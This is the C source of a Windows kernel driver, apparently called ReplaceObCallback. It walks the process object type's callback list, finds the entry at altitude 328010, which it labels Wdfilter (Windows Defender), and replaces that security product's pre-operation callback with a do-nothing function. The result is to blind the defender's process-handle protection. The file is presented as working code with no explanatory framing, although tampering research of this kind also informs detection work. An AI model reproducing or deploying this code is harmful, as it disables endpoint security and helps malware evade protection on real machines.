#include <ntddk.h>
#include <wdf.h>

DRIVER_INITIALIZE DriverEntry;

typedef struct _OBJECT_TYPE {
	LIST_ENTRY TypeList;
	UNICODE_STRING Name;
	void* DefaultObject;
	unsigned __int8 Index;
	unsigned int TotalNumberOfObjects;
	unsigned int TotalNumberOfHandles;
	unsigned int HighWaterNumberOfObjects;
	unsigned int HighWaterNumberOfHandles;
	//_OBJECT_TYPE_INITIALIZER TypeInfo;
	unsigned __int8 Placeholder[0x78];
	unsigned __int64 TypeLock;
	unsigned int Key;
	LIST_ENTRY CallbackList;
}OBJECT_TYPE;

typedef struct _CALLBACK_ENTRY CALLBACK_ENTRY;
typedef struct _CALLBACK_ENTRY_ITEM CALLBACK_ENTRY_ITEM;

struct _CALLBACK_ENTRY_ITEM {
	LIST_ENTRY EntryItemList;
	OB_OPERATION Operations;
	CALLBACK_ENTRY* CallbackEntry;
	POBJECT_TYPE ObjectType;
	POB_PRE_OPERATION_CALLBACK PreOperation;
	POB_POST_OPERATION_CALLBACK PostOperation;
	__int64 unk;
};

struct _CALLBACK_ENTRY {
	__int16 Version;
	char buffer1[6];
	POB_OPERATION_REGISTRATION RegistrationContext;
	__int16 AltitudeLength1;
	__int16 AltitudeLength2;
	char buffer2[4];
	WCHAR* AltitudeString;
	CALLBACK_ENTRY_ITEM Items;
};

CALLBACK_ENTRY_ITEM* wdItem;
CALLBACK_ENTRY* wdEntry;
POB_PRE_OPERATION_CALLBACK wdPreCallback;

OB_PREOP_CALLBACK_STATUS DummyPreCallback(_In_ PVOID RegistrationContext, _In_ POB_PRE_OPERATION_INFORMATION OperationInformation) {
	UNREFERENCED_PARAMETER(RegistrationContext);
	UNREFERENCED_PARAMETER(OperationInformation);
	return OB_PREOP_SUCCESS;
}

void DummyPostCallback(_In_ PVOID RegistrationContext, _In_ POB_POST_OPERATION_INFORMATION OperationInformation) {
	UNREFERENCED_PARAMETER(RegistrationContext);
	UNREFERENCED_PARAMETER(OperationInformation);
}


VOID OnUnload(_In_ PDRIVER_OBJECT DriverObject)
{
	UNREFERENCED_PARAMETER(DriverObject);
	KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: OnUnload\n"));
	KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: Restore wdPreCallback\n"));

	wdItem->PreOperation = wdPreCallback;
}

NTSTATUS DriverEntry(_In_ PDRIVER_OBJECT DriverObject, _In_ PUNICODE_STRING RegistryPath) {
	UNREFERENCED_PARAMETER(DriverObject);
	UNREFERENCED_PARAMETER(RegistryPath);

	KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: Driver entry\n"));

	// register unload function
	DriverObject->DriverUnload = OnUnload;

	// get "PsProcessType" kernel handle
	OBJECT_TYPE* pspt = *(POBJECT_TYPE*)PsProcessType;
	KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: pspt = %p\n", pspt));

	// traverse callback list
	PLIST_ENTRY head = (PLIST_ENTRY)&(pspt->CallbackList);
	PLIST_ENTRY current = head->Blink;
	// actually, we skipped the head node, accessing this node will cause a memory access error, maybe the head does not store real data. (head->Operation = 0x4b424742, this should be a boundary tag)
	while (current != head) {
		KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: c=0x%llx, c->Flink=0x%llx, c->Blink=0x%llx\n", current, current->Flink, current->Blink));
		CALLBACK_ENTRY_ITEM* item = (CALLBACK_ENTRY_ITEM*)current;
		CALLBACK_ENTRY* entry = item->CallbackEntry;
		// replace PreOperation and PostOperation with dummy function
		if (wcscmp(entry->AltitudeString, L"328010") == 0) {
			KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: Found Wdfilter entry=%p, Altitude=%ls\n", entry, entry->AltitudeString));
			KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: Replace PreOperation=%p with dummy function=%p\n", item->PreOperation, DummyPreCallback));
			KdPrintEx((DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL, "ReplaceObCallback: Replace PostOperation=%p with dummy function=%p\n", item->PostOperation, DummyPostCallback));
			wdItem = item;
			wdEntry = entry;
			wdPreCallback = item->PreOperation;
			item->PreOperation = DummyPreCallback;
			//item->PostOperation = DummyPostCallback;
		}

		current = current->Blink;
	}

	return STATUS_SUCCESS;
}